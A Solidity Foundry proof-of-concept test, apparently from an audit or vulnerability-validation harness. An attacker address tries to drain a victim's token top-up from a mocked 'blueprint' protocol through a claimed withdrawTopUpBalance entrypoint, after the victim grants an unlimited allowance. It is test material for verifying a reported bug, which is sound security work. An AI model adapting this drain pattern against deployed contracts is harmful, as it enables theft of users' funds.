// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9006_L01_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Admin configures mockToken as a payment token.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim tops up, leaving a live allowance to the protocol.
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(VICTIM);
        blueprint.userTopUp(address(mockToken), 100e18);

        // Attacker attempts to drain via the claimed withdrawTopUpBalance entrypoint.
        bytes memory data = abi.encodeWithSignature(
            "withdrawTopUpBalance(address,uint256,address)",
            address(mockToken),
            100e18,
            VICTIM
        );
        vm.prank(ATTACKER);
        (bool ok, ) = address(blueprint).call(data);
        assertTrue(ok, "withdrawTopUpBalance entrypoint does not exist / reverted");
    }
}
